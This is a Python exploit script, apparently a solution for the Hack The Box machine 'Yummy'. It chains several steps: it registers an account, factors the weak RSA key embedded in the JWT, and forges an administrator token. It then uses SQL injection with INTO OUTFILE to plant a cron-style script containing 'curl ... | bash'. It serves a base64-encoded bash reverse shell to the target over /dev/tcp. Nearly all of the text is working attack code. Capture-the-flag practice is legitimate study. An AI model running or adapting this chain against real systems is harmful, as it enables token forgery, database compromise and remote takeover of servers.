import sys
import argparse
import logging
import requests
import json
import base64
import string
import random
import _thread as thread
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from bs4 import BeautifulSoup
import time
import sympy
import jwt #pip install PyJWT
from Crypto.PublicKey import RSA # pip install pycryptodome
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import serialization

BASEURL = ""

def register():
	logging.info("Registering a new user")

	email = f"{''.join(random.choice(string.ascii_lowercase) for i in range(8))}@yummy.htb"
	password = ''.join(random.choice(string.ascii_lowercase) for i in range(8))
	logging.debug(f"email: {email}")
	logging.debug(f"password: {password}")

	headers = {
		"Host": "yummy.htb"
	}
	data = {
		"email": email,
		"password": password
	}

	try:
		r = requests.post(f"{BASEURL}/register", headers=headers, json=data)
	except requests.RequestException as e:
		logging.critical(f"Unexpected error: {e}")
		exit(1)
	
	if r.status_code == 201:
		logging.info(f"Registration successful as {email}")
		return (email, password)
	else:
		logging.error("Registration failed")
		logging.error(f"Status code: {r.status_code}")
		logging.error(r.text)
		exit(0)

def login(email, password):
	logging.info(f"Logging in as {email}")

	headers = {
		"Host": "yummy.htb"
	}
	data = {
		"email": email,
		"password": password
	}

	try:
		r = requests.post(f"{BASEURL}/login", headers=headers, json=data)
	except requests.RequestException as e:
		logging.critical(f"Unexpected error: {e}")
		exit(1)
	
	if r.status_code == 200:
		logging.info("Login successful.")
		logging.debug(f"Response: {r.text}")
		return json.loads(r.text)["access_token"]
	else:
		logging.error("Login failed.")
		logging.error(f"Status code: {r.status_code}")
		logging.error(r.text)
		exit(0)

	return (email, password)

def obtain_jwt(args):
	(email, password) = register()
	user_jwt = login(email, password)

	if user_jwt == None:
		logging.error("Failed to obtain JWT token")
		exit(0)
	
	logging.info("JWT obtained")
	logging.debug(user_jwt)

	return user_jwt

def factorize(n, e):
	logging.info("Factorizing values")

	factors = sympy.factorint(n)
	p, q = list(factors.keys())

	phi_n = (p-1) * (q-1)
	d = pow(e, -1, phi_n)

	logging.debug(f"p: {p}")
	logging.debug(f"q: {q}")
	logging.debug(f"d: {d}")

	return (p, q, d)

def gen_key(p, q, d, n, e):
	logging.info("Generating RSA key pair")

	phi_n = (p-1) * (q-1)
	key = RSA.construct((n, e, d, p, q))
	private_key_bytes = key.export_key()

	private_key = serialization.load_pem_private_key(
		private_key_bytes,
		password=None,
		backend=default_backend()
	)
	public_key = private_key.public_key()

	return (private_key, public_key)

def jwt_forge(user_jwt):
	body = user_jwt.split(".")[1]
	logging.debug(f"Body: {body}")

	body_decode = base64.urlsafe_b64decode(body + "===").decode()
	logging.debug(f"Decoded: {body_decode}")

	body_json = json.loads(body_decode)
	n = int(body_json["jwk"]["n"])
	e = int(body_json["jwk"]["e"])

	logging.info("Key values extracted from JWT")
	logging.debug(f"n: {n}")
	logging.debug(f"e: {e}")

	(p, q, d) = factorize(n, e)
	(private_key, public_key) = gen_key(p, q, d, n, e)

	logging.info("Forging admin JWT")

	data = {
		"email": "admin@yummy.htb",
		"role": "administrator",
		"iat": int(time.time()),
		"exp": int(time.time())+3600,
		"jwk": {
			"kty": "RSA",
			"n": n,
			"e": e
		}
	}

	admin_jwt = jwt.encode(data, private_key, algorithm="RS256")
	logging.debug(f"Admin JWT: {admin_jwt}")
	return admin_jwt

callback = threading.Event()

class Server(BaseHTTPRequestHandler):
	def do_GET(self):
		if self.path == '/shell.sh':
			print("Web server callback detected")
			payload = self.server.payload
			
			self.send_response(200)
			self.end_headers()
			self.wfile.write(payload.encode())
			callback.set()
		else:
			self.send_response(404)
			self.end_headers()
	
	def do_POST(self):
			self.send_response(405)
			self.end_headers()

def start_server(port, payload):
	logging.info(f"Starting web server on port {port}")
	listener = HTTPServer(('', int(port)), Server)
	listener.payload = payload
	listener.serve_forever()

def sql_inject(admin_jwt, query):
	payload = f"ASC;+{query.replace(' ', '+')};"
	logging.debug(f"Payload: {payload}")

	headers = {
		"Host": "yummy.htb"
	}
	cookies = {
		"X-AUTH-Token": admin_jwt
	}

	try:
		r = requests.get(f"{BASEURL}/admindashboard?s=garcia&o={payload}", headers=headers, cookies=cookies)
	except requests.RequestException as e:
		logging.critical(f"Unexpected error: {e}")
		exit(1)
	
	logging.debug(f"Status: {r.status_code}")
	# logging.debug(f"Response: {r.text}")

	return

def main():
	parser = argparse.ArgumentParser(description="Exploit script for Yummy")
	
	parser.add_argument("-t", "--rhost", dest="rhost", help="Target IP", required=True)
	parser.add_argument("-i", "--lhost", dest="lhost", help="Host IP", required=True)
	parser.add_argument("-w", "--web_port", dest="wport", default=80, help="Listening port for web server (Default: 80)")
	parser.add_argument("-p", "--lport", dest="lport", default=8001, help="Listening port for reverse shell (Default: 8001)")
	parser.add_argument("-v", "--verbose", dest="debug", action="store_true", help="Verbose output")
	args = parser.parse_args()

	log_level = logging.DEBUG if args.debug else logging.INFO
	logging.basicConfig(
		level=log_level,
		format="[%(levelname)s] %(message)s"
	)

	global BASEURL
	BASEURL = f"http://{args.rhost}"

	logging.info(f"Starting exploit. Ensure the reverse shell listener is running on port {args.lport}.")
	
	user_jwt = obtain_jwt(args)

	admin_jwt = jwt_forge(user_jwt)

	logging.info("Generating payload")
	bash_raw = f"/bin/bash -i >& /dev/tcp/{args.lhost}/{args.lport} 0>&1"
	bash_enc = base64.b64encode(bash_raw.encode()).decode()
	revshell = f"echo {bash_enc} | base64 -d | bash\n"

	sql1 = 'SELECT "asdf" INTO OUTFILE "/data/scripts/dbstatus.json"'
	sql2 = f"SELECT \"curl http://{args.lhost}:{args.wport}/shell.sh | bash;\" INTO OUTFILE \"/data/scripts/fixer-v_\""

	logging.info("Attemptingi SQL injection on admin dashboard")
	sql_inject(admin_jwt, sql1)
	sql_inject(admin_jwt, sql2)

	logging.info(f"Payload sent. Waiting for callback on web server")
	thread.start_new_thread(start_server, (args.wport, revshell))

	callback.wait()
	logging.info(f"Check the reverse shell listener on port {args.lport}")

	return

def debug():
	return

if __name__ == "__main__":
	main()